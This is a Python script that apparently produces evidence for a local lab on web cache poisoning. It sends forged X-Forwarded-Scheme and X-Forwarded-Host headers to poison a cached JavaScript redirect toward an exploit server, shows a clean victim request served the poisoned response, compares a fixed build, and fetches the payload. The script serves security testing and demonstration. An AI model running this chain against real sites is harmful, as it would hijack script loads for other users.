#!/usr/bin/env python3
"""Produce evidence/raw-poison-transcript.txt from a real run of the chain."""
import asyncio
import pathlib
import ssl
import urllib.request

import aiohttp

HOST = "academy.lvh.me:3200"
SECURE_HOST = "academy.lvh.me:3201"
BASE = "http://127.0.0.1:3200"
SECURE = "http://127.0.0.1:3201"
URL = "/resources/js/tracking.js"
EXPLOIT = "https://localhost:9444/resources/js/tracking.js"
OUT = pathlib.Path(__file__).resolve().parent.parent / "evidence" / "raw-poison-transcript.txt"


def line(status, headers):
    return (f"=> HTTP {status}  Location: {headers.get('Location', '-')}  "
            f"X-Cache: {headers.get('X-Cache', '-')}  Vary: {headers.get('Vary', '-')}")


async def main():
    out = ["Web cache poisoning with multiple headers — raw transcript (local lab)", ""]
    async with aiohttp.ClientSession() as s:
        # reset cache
        async with s.get(BASE + "/reset", headers={"Host": HOST}, allow_redirects=False):
            pass

        out += ["--- STEP 1: X-Forwarded-Scheme alone (cache-buster) ---",
                f"GET {URL}?cb=1   Host: {HOST}", "X-Forwarded-Scheme: nothttps"]
        async with s.get(BASE + URL + "?cb=1", headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps"}, allow_redirects=False) as r:
            out += [line(r.status, r.headers), ""]

        out += ["--- STEP 2: + X-Forwarded-Host (cache-buster) ---",
                f"GET {URL}?cb=2   Host: {HOST}", "X-Forwarded-Scheme: nothttps",
                "X-Forwarded-Host: example.com"]
        async with s.get(BASE + URL + "?cb=2", headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "example.com"}, allow_redirects=False) as r:
            out += [line(r.status, r.headers), ""]

        out += ["--- STEP 3: POISON the clean URL (no cache-buster) -> exploit server ---",
                f"GET {URL}   Host: {HOST}", "X-Forwarded-Scheme: nothttps",
                "X-Forwarded-Host: localhost:9444"]
        async with s.get(BASE + URL, headers={"Host": HOST, "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "localhost:9444"}, allow_redirects=False) as r:
            out += [line(r.status, r.headers), ""]

        out += ["--- STEP 4: VICTIM request (clean, NO headers, same URL) ---",
                f"GET {URL}   Host: {HOST}"]
        async with s.get(BASE + URL, headers={"Host": HOST}, allow_redirects=False) as r:
            out += [line(r.status, r.headers),
                    "    ^ poisoned cache served to a clean request", ""]

        out += ["--- STEP 5: FIXED build ignores the headers + Varys the cache ---",
                f"GET {URL}   Host: {SECURE_HOST}", "X-Forwarded-Scheme: nothttps",
                "X-Forwarded-Host: localhost:9444"]
        async with s.get(SECURE + URL, headers={"Host": SECURE_HOST, "X-Forwarded-Scheme": "nothttps", "X-Forwarded-Host": "localhost:9444"}, allow_redirects=False) as r:
            out += [line(r.status, r.headers),
                    "    ^ no redirect -> nothing to poison", ""]

        # reset so the lab is left un-poisoned
        async with s.get(BASE + "/reset", headers={"Host": HOST}, allow_redirects=False):
            pass

    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with urllib.request.urlopen(EXPLOIT, context=ctx, timeout=10) as r:
        body = r.read().decode()
    out += [f"--- STEP 6: exploit server payload ({EXPLOIT}) ---",
            f"=> {r.status}  body: {body}"]

    OUT.write_text("\n".join(out) + "\n", encoding="utf-8")
    print("\n".join(out))


asyncio.run(main())